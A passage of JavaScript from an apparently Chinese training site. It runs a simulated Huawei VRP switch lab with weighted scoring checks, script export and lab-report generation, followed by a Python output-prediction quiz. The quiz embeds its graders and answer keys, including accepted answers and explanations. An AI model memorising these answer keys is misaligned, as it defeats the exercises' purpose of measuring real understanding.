      { n: "VLAN 40 + GE0/0/4 划进去", w: 2, f: function () { var f = D.ifs["GigabitEthernet0/0/4"]; return !!D.vlans["40"] && f.link === "access" && f.pvid === 40; } },
      { n: "Eth-Trunk1 放通 VLAN 40", w: 1, f: function () { var t = D.ifs["Eth-Trunk1"]; return !!t && t.allow.indexOf(40) > -1; } },
      { n: "Vlanif40 地址并对上", w: 2, f: function () { var v = D.ifs["Vlanif40"]; return !!v && v.ip === "192.168.40.1" && v.mask === 24 && vlanifUp("Vlanif40"); } },
      { n: "接口地址池开着", w: 2, f: function () { var p = D.dhcp && D.dhcp.pools && D.dhcp.pools["Vlanif40"]; return !!p && p.select === "interface"; } },
      { n: "OSPF 宣告 192.168.40.0/24", w: 3, f: function () { return !!(D.ospf && D.ospf.areas && D.ospf.areas["0"] && D.ospf.areas["0"].nets.some(function (x) { return x.net === "192.168.40.0" && x.wild === "0.0.0.255"; })); } }
    ]
  };
  /* 过关时把当时的分数记下来，之后改设备不清历史（报告用的就是这份） */
  var SC = {};

  function scoreOf(tk) {
    var rows = PTS[tk.id] || [{ n: "整关配置达标", w: 10, f: tk.test }];
    var got = 0, tot = 0, out = [];
    rows.forEach(function (r) {
      var ok = false;
      try { ok = !!r.f(); } catch (e) { ok = false; }
      tot += r.w;
      if (ok) got += r.w;
      out.push({ n: r.n, w: r.w, ok: ok });
    });
    return { got: Math.round(got * 10) / 10, tot: Math.round(tot * 10) / 10, rows: out };
  }
  function totalScore() {
    /* 只算已通过的关（过关时存下来的分数）；没过的不给分，避免半成品把总分撑起来 */
    var got = 0, tot = 0;
    TASKS.forEach(function (tk) {
      tot += 10;
      var s = SC[tk.id];
      if (s) got += s.got;
    });
    return { got: Math.round(got * 10) / 10, tot: Math.round(tot * 10) / 10 };
  }

  /* ---------------- 渲染 ---------------- */
  function term() { return document.getElementById("vrTerm"); }

  function push(line, cls) {
    var t = term();
    if (!t) return;
    var d = document.createElement("div");
    d.className = cls || "";
    d.innerHTML = line;
    t.appendChild(d);
    while (t.children.length > TERM_MAX) t.removeChild(t.firstChild);
    t.scrollTop = t.scrollHeight;
  }

  function renderList() {
    var host = document.getElementById("vrList");
    if (!host) return;
    host.innerHTML = TASKS.map(function (tk, i) {
      return '<div class="lt-item' + (i === cur ? " on" : "") + (done[tk.id] ? " done" : "") +
        '" data-vt="' + i + '"><span class="lt-dot">✓</span><span class="lt-n">' +
        (i + 1 < 10 ? "0" : "") + (i + 1) + '</span><span class="lt-t">' + escF(tk.t) + "</span></div>";
    }).join("");
    var p = document.getElementById("vrProg");
    if (p) p.textContent = Object.keys(done).filter(function (k) { return done[k]; }).length + " / " + TASKS.length;
    var box = document.getElementById("vrList");
    if (box && !box._bound) {
      box._bound = true;
      box.addEventListener("click", function (e) {
        var it = e.target.closest ? e.target.closest("[data-vt]") : null;
        if (!it) return;
        cur = parseInt(it.getAttribute("data-vt"), 10) || 0;
        D.view = "user"; D.ctx = null;
        var wh0 = document.getElementById("vrWhere"); if (wh0) wh0.textContent = promptStr();
        renderList(); renderBrief();
        var inp = document.getElementById("vrCmd");
        if (inp) inp.focus();
      });
    }
  }

  function renderBrief() {
    var box = document.getElementById("vrBrief");
    if (!box) return;
    var tk = TASKS[cur];
    if (!tk) { box.innerHTML = ""; return; }
    var sc = scoreOf(tk);
    var rows = sc.rows.map(function (r) {
      return '<tr class="' + (r.ok ? "ok" : "") + '"><td>' + (r.ok ? "✓" : "○") + "</td><td>" + escF(r.n) +
        '</td><td style="text-align:right">' + (r.ok ? r.w : 0) + " / " + r.w + "</td></tr>";
    }).join("");
    box.innerHTML = '<div class="lb-ti">第 ' + (cur + 1) + " 关 · " + escF(tk.t) +
      (done[tk.id] ? ' <span style="color:var(--brand);font-size:12px">已通过</span>' : "") +
      '<span class="lb-score">' + sc.got + " / " + sc.tot + " 分</span></div>" +
      "<div>" + tk.brief + "</div>" +
      '<table class="lb-pts"><tbody>' + rows + "</tbody></table>" +
      '<div class="lb-row"><button class="lb-btn" id="vrHint">给点提示</button>' +
      '<button class="lb-btn" id="vrCfg">看当前配置</button>' +
      '<button class="lb-btn" id="vrEnsp">搬到 eNSP 真机做</button>' +
      '<button class="lb-btn" id="vrReport">导出实验报告</button>' +
      '<button class="lb-btn" id="vrReset">重置设备</button></div>' +
      '<div class="lb-ans" id="vrAns">参考命令：<pre style="margin:6px 0 0;white-space:pre-wrap">' + escF(tk.answer) + "</pre></div>" +
      '<div class="lb-ans" id="vrEnspBox"></div>' +
      '<div class="lb-ans" id="vrRepBox"></div>';
    var h = document.getElementById("vrHint"), a = document.getElementById("vrAns");
    if (h) h.addEventListener("click", function () {
      a.classList.add("show");
      push('<span class="lb-tip">提示：' + escF(tk.hint) + "</span>", "lb-tip");
    });
    var c = document.getElementById("vrCfg");
    if (c) c.addEventListener("click", function () { run("display current-configuration"); });
    var en = document.getElementById("vrEnsp");
    if (en) en.addEventListener("click", function () { showEnsp(tk); });
    var rp = document.getElementById("vrReport");
    if (rp) rp.addEventListener("click", function () { showReport(); });
    var r = document.getElementById("vrReset");
    if (r) r.addEventListener("click", function () {
      if (!confirm("把 VRP 设备恢复出厂（不动已通关记录）？")) return;
      var keep = done, keepSc = SC;
      D = blankDev();
      done = keep; SC = keepSc;
      saveState();
      var t = term(); if (t) t.innerHTML = "";
      banner();
      push('<span class="lb-tip">设备已恢复出厂配置。</span>', "lb-tip");
      var wh = document.getElementById("vrWhere");
      if (wh) wh.textContent = promptStr();
      renderBrief();
    });
  }

  /* 每敲一条命令就刷一次分：国家平台那种“边做边看达成度”，不用等过关 */
  function paintScore() {
    var tk = TASKS[cur];
    if (!tk) return;
    var sc = scoreOf(tk);
    var el = document.querySelector("#vrBrief .lb-score");
    if (el) el.textContent = sc.got + " / " + sc.tot + " 分";
    var tb = document.querySelector("#vrBrief .lb-pts tbody");
    if (tb) tb.innerHTML = sc.rows.map(function (r) {
      return '<tr class="' + (r.ok ? "ok" : "") + '"><td>' + (r.ok ? "✓" : "○") + "</td><td>" + escF(r.n) +
        '</td><td style="text-align:right">' + (r.ok ? r.w : 0) + " / " + r.w + "</td></tr>";
    }).join("");
    try { paintMap(); } catch (e) {}
  }

  /* 迁移到真 eNSP：把这一关的脚本、设备型号、连线关系一次给全，粘过去就能真配 */
  var TOPO_HINT = "拓扑：一台 S5700（或 S3700）当主设备；GE0/0/1、GE0/0/2 各接一台 PC；GE0/0/3 接上级交换机做 trunk；GE0/0/4 接出口 / PC（按本关要求）。";
  function showEnsp(tk) {
    var box = document.getElementById("vrEnspBox");
    if (!box) return;
    box.classList.add("show");
    box.innerHTML = "<b>在 eNSP 里真做这一关</b>" +
      '<div class="lb-ensp">1. 拖设备：交换机选 <code>S5700</code>（VRP V200R 系列），终端选 <code>PC</code>。' +
      "<br>2. 连线：" + escF(TOPO_HINT) +
      "<br>3. 双击交换机进命令行，先把下面整段脚本粘进去（eNSP 支持右键粘贴）；<b>粘之前确认已经在 <code>&lt;Huawei&gt;</code> 用户视图</b>。" +
      "<br>4. 配完用 <code>display current-configuration</code> 对一遍，再按本页的判分点逐条核。" +
      "<br>5. eNSP 本身有「考试工程」：评分点 + 答案卷 + 自动批量评分。这页给的是同一套判分口径的预览版。</div>" +
      '<div class="lb-row"><button class="lb-btn" id="vrCopy">复制本关脚本</button>' +
      '<button class="lb-btn" id="vrDl">下载 .txt</button></div>' +
      '<pre class="lb-code" id="vrCode">' + escF(tk.answer) + "</pre>";
    var cp = document.getElementById("vrCopy");
    if (cp) cp.addEventListener("click", function () {
      var txt = tk.answer;
      try {
        navigator.clipboard.writeText(txt).then(function () {
          push('<span class="lb-ok">脚本已复制，去 eNSP 里粘。</span>', "lb-ok");
        }, function () { fallbackCopy(txt); });
      } catch (e) { fallbackCopy(txt); }
    });
    var dl = document.getElementById("vrDl");
    if (dl) dl.addEventListener("click", function () {
      download("vrp-" + tk.id + "-" + tk.t.replace(/[^\u4e00-\u9fa5A-Za-z0-9]+/g, "") + ".txt",
        "# " + tk.t + "\n# " + TOPO_HINT + "\n" + tk.answer + "\n", "text/plain");
    });
  }
  function fallbackCopy(txt) {
    var ta = document.createElement("textarea");
    ta.value = txt; ta.style.position = "fixed"; ta.style.left = "-9999px";
    document.body.appendChild(ta); ta.select();
    try { document.execCommand("copy"); push('<span class="lb-ok">脚本已复制。</span>', "lb-ok"); }
    catch (e) { push('<span class="lb-no">复制失败，手动选中下面的脚本。</span>', "lb-no"); }
    document.body.removeChild(ta);
  }
  function download(name, text, mime) {
    try {
      var blob = new Blob(["\ufeff" + text], { type: (mime || "text/plain") + ";charset=utf-8" });
      var a = document.createElement("a");
      a.href = URL.createObjectURL(blob);
      a.download = name;
      document.body.appendChild(a); a.click();
      setTimeout(function () { URL.revokeObjectURL(a.href); a.remove(); }, 1500);
      push('<span class="lb-ok">已生成下载：' + escF(name) + "</span>", "lb-ok");
    } catch (e) {
      push('<span class="lb-no">这个浏览器不让直接下载，改用复制。</span>', "lb-no");
    }
  }

  /* 实验报告：照国家平台那套「成绩构成 + 步骤得分 + 评语」出 Markdown */
  function reportMd() {
    var t = totalScore();
    var d = new Date();
    var pad = function (n) { return (n < 10 ? "0" : "") + n; };
    var when = d.getFullYear() + "-" + pad(d.getMonth() + 1) + "-" + pad(d.getDate()) + " " + pad(d.getHours()) + ":" + pad(d.getMinutes());
    var passN = TASKS.filter(function (x) { return done[x.id]; }).length;
    var L = [];
    L.push("# 灵度工坊 · VRP 虚练台实验报告");
    L.push("");
    L.push("- 生成时间：" + when);
    L.push("- 设备环境：本机浏览器内 VRP 模拟器（不连真机、不发请求），命令按华为 VRP 语法");
    L.push("- 完成情况：" + passN + " / " + TASKS.length + " 关；得分 " + t.got + " / " + t.tot + "（" + Math.round(t.got * 100 / t.tot) + "%）");
    L.push("- 成绩构成：每关 10 分，按判分点拆（配置点全中才满分）");
    L.push("");
    L.push("## 一、关卡得分明细");
    L.push("");
    L.push("| # | 关卡 | 状态 | 得分 | 没拿到的点 |");
    L.push("|---|---|---|---|---|");
    TASKS.forEach(function (tk, i) {
      var s = SC[tk.id] || { got: 0, tot: 10, rows: [] };
      var miss = s.rows.filter(function (r) { return !r.ok; }).map(function (r) { return r.n; }).join("；") ||
        (done[tk.id] ? "—" : "整关未做");
      L.push("| " + (i + 1) + " | " + tk.t + " | " + (done[tk.id] ? "已通过" : "未通过") + " | " + s.got + " / " + s.tot + " | " + miss + " |");
    });
    L.push("");
    L.push("## 二、我做过的事（按关汇总的参考命令，可直接搬到 eNSP）");
    TASKS.forEach(function (tk, i) {
      if (!done[tk.id]) return;
      L.push("");
      L.push("### 第 " + (i + 1) + " 关 · " + tk.t);
      L.push("```");
      L.push(tk.answer);
      L.push("```");
    });
    if (!passN) { L.push(""); L.push("（还没有通过的关卡。）"); }
    L.push("");
    L.push("## 三、评语");
    var pct = t.got * 100 / t.tot;
    L.push(pct >= 90 ? "- 判分点基本全中，可以往 eNSP 真机整网综合做。" :
      pct >= 60 ? "- 主干能配，缺的点集中在个别参数上，按上表「没拿到的点」逐条补。" :
        "- 大部分判分点还没拿到，先把 01–06 关的二层部分做顺再往后。");
    L.push("- 说明：这份报告由本机浏览器生成，数据只在你这台机器上，不上传任何地方。");
    return L.join("\n");
  }
  function showReport() {
    var box = document.getElementById("vrRepBox");
    if (!box) return;
    box.classList.add("show");
    var md = reportMd();
    box.innerHTML = "<b>实验报告（Markdown，可直接交或粘进文档）</b>" +
      '<div class="lb-row"><button class="lb-btn" id="vrRepCopy">复制报告</button>' +
      '<button class="lb-btn" id="vrRepDl">下载 .md</button></div>' +
      '<pre class="lb-code" id="vrRepCode">' + escF(md) + "</pre>";
    var c = document.getElementById("vrRepCopy");
    if (c) c.addEventListener("click", function () {
      try { navigator.clipboard.writeText(md).then(function () { push('<span class="lb-ok">报告已复制。</span>', "lb-ok"); }, function () { fallbackCopy(md); }); }
      catch (e) { fallbackCopy(md); }
    });
    var d = document.getElementById("vrRepDl");
    if (d) d.addEventListener("click", function () { download("灵度工坊-VRP实验报告.md", md, "text/markdown"); });
  }

  function markDone(tk) {
    if (done[tk.id]) return;
    done[tk.id] = true;
    var snap = scoreOf(tk);
    SC[tk.id] = { got: snap.got, tot: snap.tot, rows: snap.rows };
    saveState();
    push('<span class="lb-ok">✓ 第 ' + (cur + 1) + " 关通过：" + escF(tk.t) + "　得分 " + snap.got + " / " + snap.tot + "</span>", "lb-ok");
    renderList(); renderBrief(); bootPlat();
    /* 换关回用户视图：真机在接口视图里打 system-view 会报错，这里替学生省掉 quit */
    D.view = "user"; D.ctx = null; OUT = ""; ERR = "";
    var wh = document.getElementById("vrWhere"); if (wh) wh.textContent = promptStr();
    var next = -1;
    for (var i = cur + 1; i < TASKS.length; i++) if (!done[TASKS[i].id]) { next = i; break; }
    if (next < 0) for (var j = 0; j < TASKS.length; j++) if (!done[TASKS[j].id]) { next = j; break; }
    if (next > -1) {
      setTimeout(function () {
        cur = next; renderList(); renderBrief();
        push('<span class="lb-dim">下一关：' + escF(TASKS[next].t) + "</span>", "lb-dim");
      }, 900);
    } else {
      push('<span class="lb-ok">VRP ' + TASKS.length + ' 关全过。判分看的是设备状态，不是命令文本：改错会判不过。</span>', "lb-ok");
    }
  }

  function bootPlat() {
    try { if (window.__LD_PLAT_REFRESH) window.__LD_PLAT_REFRESH(); } catch (e) {}
    try { paintMap(); } catch (e) {}
  }

  function run(line) {
    var t = term();
    if (!t) return;
    var raw = String(line || "");
    if (!raw.trim()) return;
    push('<span class="lb-cmd"><span class="ps">' + escF(promptStr()) + "</span> " + escF(raw) + "</span>", "lb-cmd");

    /* save / reset 的 Y/N 确认 */
    if (D.pendingSave) {
      D.pendingSave = false;
      if (/^y/i.test(raw.trim())) {
        D.saved = true; saveState();
        push('<span class="lb-out">Info: The configuration is written to the device successfully.</span>', "lb-out");
      } else {
        push('<span class="lb-out">Info: Save cancelled.</span>', "lb-out");
      }
      judgeAll(raw, "");
      return;
    }
    if (D.pendingReset) {
      D.pendingReset = false;
      if (/^y/i.test(raw.trim())) {
        D = blankDev(); saveState();
        push('<span class="lb-out">Info: Configuration reset to default.</span>', "lb-out");
        var wh2 = document.getElementById("vrWhere"); if (wh2) wh2.textContent = promptStr();
      }
      return;
    }

    var tokens = raw.trim().split(/\s+/);
    handle(tokens);
    if (ERR) push('<span class="lb-err">' + escF(ERR) + "</span>", "lb-err");
    if (OUT) push('<span class="lb-out">' + escF(OUT) + "</span>", "lb-out");
    if (!ERR) {
      D.hist = D.hist || [];
      D.hist.push(raw.trim());
      if (D.hist.length > 100) D.hist.shift();
      saveState();
    }
    var wh = document.getElementById("vrWhere");
    if (wh) wh.textContent = promptStr();
    judgeAll(raw, OUT);
  }

  function judgeAll(cmd, o) {
    var hit = -1;
    TASKS.forEach(function (x, i) {
      if (done[x.id] || hit > -1) return;
      var ok = false;
      try { ok = !!x.test(); } catch (e) {}
      if (ok) hit = i;
    });
    if (hit > -1) { cur = hit; markDone(TASKS[hit]); }
  }

  /* Tab 补全：按视图给候选，唯一则补全，多个则列出 */
  var CAND = {
    user: ["system-view", "display", "ping", "save", "quit", "reset"],
    system: ["sysname", "vlan", "interface", "ip route-static", "dhcp enable", "acl number", "ospf",
      "display", "undo", "quit", "return", "save"],
    eth: ["port link-type", "port default vlan", "port trunk allow-pass vlan", "port trunk pvid vlan",
      "eth-trunk", "description", "shutdown", "undo", "display", "quit", "return"],
    trunkif: ["mode lacp", "port link-type", "port trunk allow-pass vlan", "description", "shutdown",
      "undo", "display", "quit", "return"],
    vlanif: ["ip address", "dhcp select interface", "dhcp server dns-list", "dhcp server lease",
      "description", "shutdown", "undo", "display", "quit", "return"],
    sub: ["dot1q termination vid", "ip address", "arp broadcast enable", "dhcp select interface",
      "description", "shutdown", "undo", "display", "quit", "return"],
    acl: ["rule", "undo rule", "display", "quit"],
    ospf: ["router-id", "area", "display", "quit", "return"],
    ospfarea: ["network", "display", "quit", "return"]
  };
  function cands() {
    if (D.view === "user") return CAND.user;
    if (D.view === "system") return CAND.system;
    if (D.view === "acl") return CAND.acl;
    if (D.view === "ospf") return CAND.ospf;
    if (D.view === "ospfarea") return CAND.ospfarea;
    var f = D.ifs[D.ctx] || {};
    if (f.kind === "trunkif") return CAND.trunkif;
    if (f.kind === "sub") return CAND.sub;
    return f.kind === "vlanif" || f.kind === "loop" ? CAND.vlanif : CAND.eth;
  }
  function complete(input) {
    var v = input.value;
    var m = v.match(/^(.*\s)?([^\s]*)$/);
    var head = m[1] || "", w = m[2] || "";
    if (!w) return;
    var list = cands().filter(function (c) { return c.toLowerCase().indexOf(w.toLowerCase()) === 0; });
    if (!list.length) return;
    if (list.length === 1) input.value = head + list[0] + " ";
    else push('<span class="lb-out">' + escF(list.join("   ")) + "</span>", "lb-out");
  }

  function banner() {
    push('<span class="lb-dim">VRP v0.2 · 华为 S5700 交换机模拟（不连真机）：视图、命令缩写、错误提示都按 VRP 来。</span>', "lb-dim");
    push('<span class="lb-tip">' + TASKS.length + ' 关：二层 → 三层 → 路由 → DHCP/ACL/NAT → 综合。输入 ? 看当前视图可用命令。</span>', "lb-tip");
    push('<span class="lb-dim">当前：' + escF(promptStr()) + "</span>", "lb-dim");
  }

  function mount() {
    var host = document.getElementById("labVrp");
    if (!host || host._built) return;
    host._built = true;
    host.innerHTML =
      '<div class="labwrap"><aside class="labtasks">' +
      '<div class="lt-h"><span>VRP 关卡</span><b id="vrProg">0 / ' + TASKS.length + '</b></div><div id="vrList"></div>' +
      '<div class="lt-h" style="border-top:1px solid var(--line);border-bottom:0;color:var(--mute);font-size:11.5px">' +
      "<span>点关卡看要求</span><span>Tab 补全</span></div></aside>" +
      '<div><div class="labbay"><div class="lb-h"><span class="dots"><i></i><i></i><i></i></span>' +
      '<span class="lb-t">VRP · <b id="vrWhere">&lt;Huawei&gt;</b></span>' +
      '<span class="lb-r"><button id="vrHelp">?</button><button id="vrClear">clear</button>' +
      '<button id="vrCfgTop">display current-configuration</button></span></div>' +
      '<div class="labterm" id="vrTerm"></div>' +
      '<form class="labin" id="vrForm" autocomplete="off"><span class="ps">&gt;</span>' +
      '<input id="vrCmd" placeholder="system-view 开始（Tab 补全，↑↓ 调历史）" spellcheck="false"></form></div>' +
      '<div class="labbrief" id="vrBrief"></div></div></div>';

    var form = document.getElementById("vrForm");
    var inp = document.getElementById("vrCmd");
    banner();
    form.addEventListener("submit", function (e) {
      e.preventDefault();
      var v = inp.value;
      inp.value = "";
      if (v.trim()) { run(v); paintScore(); }
      inp.focus();
    });
    inp.addEventListener("keydown", function (e) {
      if (e.key === "ArrowUp") {
        e.preventDefault();
        if (!D.hist || !D.hist.length) return;
        var hi = (inp._hi === undefined ? D.hist.length : inp._hi);
        hi = Math.max(0, hi - 1);
        inp._hi = hi;
        inp.value = D.hist[hi] || "";
      } else if (e.key === "ArrowDown") {
        e.preventDefault();
        var h2 = (inp._hi === undefined ? D.hist.length : inp._hi);
        h2 = Math.min(D.hist.length, h2 + 1);
        inp._hi = h2;
        inp.value = D.hist[h2] || "";
      } else if (e.key === "Tab") {
        e.preventDefault();
        complete(inp);
      } else {
        inp._hi = undefined;
      }
    });
    var hb = document.getElementById("vrHelp");
    if (hb) hb.addEventListener("click", function () {
      push('<span class="lb-out">' + escF(cands().join("   ")) + "</span>", "lb-out");
    });
    var cb = document.getElementById("vrClear");
    if (cb) cb.addEventListener("click", function () { var t = term(); if (t) t.innerHTML = ""; banner(); });
    var ct = document.getElementById("vrCfgTop");
    if (ct) ct.addEventListener("click", function () { run("display current-configuration"); });

    renderList(); renderBrief();
  }

  /* 科目地图：三科各多少关、过了几关，点卡直接切 */
  var LIN_KEY = "tikuHub.lab.v1";
  var curMode = "linux";
  function countTrue(o) { var n = 0; if (o) for (var k in o) if (o[k]) n++; return n; }
  function readStore(k, sub) {
    try {
      var j = JSON.parse(localStorage.getItem(k) || "{}");
      return (sub ? j[sub] : j) || {};
    } catch (e) { return {}; }
  }
  function mapRows() {
    var pyTotal = window.__LD_PY && window.__LD_PY.tasks ? window.__LD_PY.tasks.length : 8;
    return [
      { m: "vrp", name: "网络 · VRP 路由交换", sub: "二层 → 三层 → 路由 → DHCP / ACL / NAT → OSPF",
        d: countTrue(done), t: TASKS.length },
      { m: "linux", name: "Linux · 命令行", sub: "文件 权限 进程 磁盘 网络 文本",
        d: countTrue(readStore(LIN_KEY)), t: window.__LD_LAB_N || 8 },
      { m: "py", name: "Python · 读代码写输出", sub: "表达式 切片 异常 类",
        d: countTrue(readStore("ld.py.v1", "done")), t: pyTotal }
    ];
  }
  function paintMap() {
    var host = document.getElementById("labMap");
    if (!host) return;
    var sumD = 0, sumT = 0;
    host.innerHTML = mapRows().map(function (r) {
      sumD += r.d; sumT += r.t;
      var pct = r.t ? Math.round(r.d * 100 / r.t) : 0;
      return '<button class="lm-card' + (curMode === r.m ? " on" : "") + '" data-lm="' + r.m + '">' +
        '<span class="lm-n">' + r.name + '</span>' +
        '<span class="lm-s">' + r.sub + '</span>' +
        '<span class="lm-bar"><i style="width:' + pct + '%"></i></span>' +
        '<span class="lm-c"><b>' + r.d + '</b> / ' + r.t + '</span>' +
        '</button>';
    }).join("") + '<div class="lm-sum"><span><b>' + sumD + '</b> / ' + sumT + ' 关　·　VRP 得分 <b>' +
      totalScore().got + "</b> / " + totalScore().tot + '</span><span>三科合起来算，各存各的进度</span></div>';
  }

  /* 模式切换：Linux / VRP / Python */
  function switchMode(mode) {
    curMode = mode;
    var lin = document.getElementById("labLinux");
    var vrp = document.getElementById("labVrp");
    var py = document.getElementById("labPy");
    if (!lin || !vrp) return;
    lin.hidden = true; vrp.hidden = true;
    if (py) py.hidden = true;
    if (mode === "vrp") { mount(); vrp.hidden = false; }
    else if (mode === "py") {
      if (py) py.hidden = false;
      if (window.__LD_PY) window.__LD_PY.mount();
    } else { lin.hidden = false; }
    document.querySelectorAll("#labModes button").forEach(function (b) {
      b.classList.toggle("on", b.getAttribute("data-lm") === mode);
    });
    try { localStorage.setItem("ld.labmode", mode); } catch (e) {}
    paintMap();
  }

  function init() {
    loadState();
    var bar = document.getElementById("labModes");
    if (!bar) return;
    bar.addEventListener("click", function (e) {
      var b = e.target.closest ? e.target.closest("[data-lm]") : null;
      if (!b) return;
      var m = b.getAttribute("data-lm");
      /* 第三格不是面板，是去资料库里那套 WPS 二级菜单定位练习 */
      if (m === "wps") {
        var drill = document.getElementById("w2Drill");
        if (drill) {
          if (location.hash !== "#wps2") location.hash = "#wps2";
          drill.scrollIntoView({ block: "center" });
          drill.classList.add("hl");
          setTimeout(function () { drill.classList.remove("hl"); }, 1600);
        }
        return;
      }
      switchMode(m);
    });
    var last = "linux";
    try { last = localStorage.getItem("ld.labmode") || "linux"; } catch (e) {}
    /* 外部页直达：index.html?lab=vrp#lab（网络单页里的入口用这条） */
    var q = "";
    try { q = (new URLSearchParams(location.search).get("lab") || "").toLowerCase(); } catch (e2) {}
    if (q === "vrp" || q === "linux" || q === "py" || q === "wps") last = q === "wps" ? "linux" : q;

    var map = document.getElementById("labMap");
    if (map) map.addEventListener("click", function (e) {
      var b = e.target.closest ? e.target.closest("[data-lm]") : null;
      if (b) switchMode(b.getAttribute("data-lm"));
    });
    paintMap();
    switchMode(last);
  }

  window.__LD_VRP = { run: run, dev: function () { return D; }, tasks: TASKS, done: function () { return done; } };
  window.__LD_LABMAP = { refresh: function () { try { paintMap(); } catch (e) {} } };
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
/* ============================================================
   Python 虚练台：8 关「读代码 → 判输出」
   为什么不做真解释器：页面上跑真 Python 要 WASM 解释器（几 MB），
   而且判分口径容易跑偏；这 8 关考的是语义细节，判「你写的输出」更准。
   判分：把作答和标准答案都归一化（去空白、去引号、小写）后比对，
   每关可列多个等价写法（比如 [1, 9] 和 [1,9]）。
   进度：localStorage 的 ld.py.v1，形如 {done:{p1:true,...}}
   ============================================================ */
(function () {
  var KEY = "ld.py.v1";

  var TASKS = [
    {
      id: "p1", t: "print(3/2) 输出什么",
      ask: "这行会打印什么？原样写出来（不用带 print 括号）。",
      code: "print(3 / 2)",
      hint: "Python 3 的 / 是真除法，结果是浮点；整除要用 //。",
      accept: ["1.5"],
      why: "3/2 = 1.5。若写 3//2 才是 1（向下取整）。"
    },
    {
      id: "p2", t: 'print("lingdu"[1:4]) 输出什么',
      ask: "切片取到的是哪几个字符？把输出写出来。",
      code: 's = "lingdu"\nprint(s[1:4])',
      hint: "切片含头不含尾：[1:4] 是下标 1、2、3 三个字符。",
      accept: ["ing"],
      why: "s = l i n g d u，下标 1、2、3 是 i n g；4 不取。"
    },
    {
      id: "p3", t: "print(sum(range(1, 5))) 输出什么",
      ask: "求和结果是多少？",
      code: "print(sum(range(1, 5)))",
      hint: "range 含头不含尾，1 到 4。",
      accept: ["10"],
      why: "range(1,5) 是 1、2、3、4，和是 10；写成 range(1,6) 才是 15。"
    },
    {
      id: "p4", t: "列表推导输出什么",
      ask: "把打印出来的整个列表写出来，格式照 Python 的样子。",
      code: "print([x * x for x in range(4) if x % 2])",
      hint: "range(4) 是 0、1、2、3；if 只要奇数。",
      accept: ["[1,9]", "[1, 9]"],
      why: "只要 1 和 3，平方得 1 和 9，所以是 [1, 9]。"
    },
    {
      id: "p5", t: "字典 get 的默认值",
      ask: "这一行打印什么？（中文照写）",
      code: 'd = {"a": 1}\nprint(d.get("b", "无"))',
      hint: "键不存在时 get 返回第二个参数，不会报错。",
      accept: ["无"],
      why: 'd 里没有 "b"，get 返回默认值「无」；换成 d["b"] 就会抛 KeyError。'
    },
    {
      id: "p6", t: "默认参数是可变对象",
      ask: "两次调用打印出来的两段，合起来是什么？照 Python 列表的写法，中间用空格隔开。",
      code: "def f(a, l=[]):\n    l.append(a)\n    return l\n\nprint(f(1), f(2))",
      hint: "默认值只在定义时创建一次，两次调用共用同一个列表。",
      accept: ["[1][1,2]", "[1] [1, 2]", "[1][1, 2]", "[1] [1,2]"],
      why: "第一次得 [1]；第二次拿到的还是同一个列表，变成 [1, 2]。要每次独立得写 l=None 再判断。"
    },
    {
      id: "p7", t: "try / except 走到哪一支",
      ask: "打印出来的是哪一行？把输出写出来。",
      code: 'try:\n    print(1 / 0)\nexcept ZeroDivisionError:\n    print("err")',
      hint: "整数除以 0 抛的是 ZeroDivisionError。",
      accept: ["err"],
      why: "1/0 抛 ZeroDivisionError，被 except 接住，打印 err；print(1/0) 那行没有输出。"
    },
    {
      id: "p8", t: "类定义了 __str__ 之后",
      ask: "打印什么？（就是 __str__ 返回的那个字符串，不带引号）",
      code: 'class A:\n    def __str__(self):\n        return "A"\n\nprint(A())',
      hint: "print 对象时调 __str__；没定义它就会打印 <__main__.A object at 0x...>。",
      accept: ["a", "A"],
      why: "print(A()) 走 __str__，返回字符串 A。"
    }
  ];

  var S = { cur: 0, done: {} };

  function load() {
    try {
      var j = JSON.parse(localStorage.getItem(KEY) || "{}");
      S.done = (j && j.done) || {};
    } catch (e) { S.done = {}; }
  }
  function save() {
    try { localStorage.setItem(KEY, JSON.stringify({ done: S.done })); } catch (e) {}
  }
  function esc(s) {
    return String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }
  function norm(s) {
    return String(s == null ? "" : s).replace(/[\s"'「」]/g, "").toLowerCase();
  }
  function doneCount() {
    var n = 0;
    TASKS.forEach(function (t) { if (S.done[t.id]) n++; });
    return n;
  }

  function renderList() {
    var host = document.getElementById("pyList");
    if (!host) return;
    host.innerHTML = TASKS.map(function (t, i) {
      return '<div class="lt-item' + (i === S.cur ? " on" : "") + '" data-i="' + i + '">' +
        '<span class="lt-dot">' + (S.done[t.id] ? "✓" : "") + "</span>" +
        "<span>" + (i + 1) + ". " + esc(t.t) + "</span></div>";
    }).join("");
    var pg = document.getElementById("pyProg");
    if (pg) pg.textContent = doneCount() + " / " + TASKS.length;
  }

  function renderTask() {
    var t = TASKS[S.cur];
    if (!t) return;
    var code = document.getElementById("pyCode");
    if (code) code.textContent = t.code;
    var brief = document.getElementById("pyBrief");
    if (!brief) return;
    brief.innerHTML = '<div class="lb-b-h"><b>' + (S.cur + 1) + ". " + esc(t.t) + "</b>" +
      (S.done[t.id] ? '<span class="py-tag">已过</span>' : "") + "</div>" +
      '<p class="py-ask">' + esc(t.ask) + "</p>" +
      '<form class="py-form" id="pyForm" autocomplete="off">' +
      '<input id="pyIn" class="py-in" placeholder="在这里写输出，回车提交" spellcheck="false">' +
      '<button type="submit">提交</button>' +
      '<button type="button" id="pyHint">提示</button>' +
      (S.done[t.id] ? '<button type="button" id="pyShow">看解析</button>' : "") +
      "</form>" +
      '<div class="py-out" id="pyOut">' + (S.done[t.id] ? '<p class="py-ok"><b>答案：</b>' + esc(t.accept[0]) + "　" + esc(t.why) + "</p>" : "") + "</div>";

    var form = document.getElementById("pyForm");
    form.addEventListener("submit", function (e) {
      e.preventDefault();
      var v = document.getElementById("pyIn").value;
      check(v);
    });
    var hb = document.getElementById("pyHint");
    if (hb) hb.addEventListener("click", function () {
      document.getElementById("pyOut").innerHTML = '<p class="py-hint">' + esc(t.hint) + "</p>";
    });
    var sb = document.getElementById("pyShow");
    if (sb) sb.addEventListener("click", function () {
      document.getElementById("pyOut").innerHTML = '<p class="py-ok"><b>答案：</b>' + esc(t.accept[0]) + "　" + esc(t.why) + "</p>";
    });
    var inp = document.getElementById("pyIn");
    if (inp) inp.focus();
  }

  function check(v) {
    var t = TASKS[S.cur], out = document.getElementById("pyOut");
    var ok = t.accept.some(function (a) { return norm(a) === norm(v); });
    if (ok) {
      S.done[t.id] = true; save(); renderList();
      out.innerHTML = '<p class="py-ok"><b>过了。</b>' + esc(t.why) + "</p>";
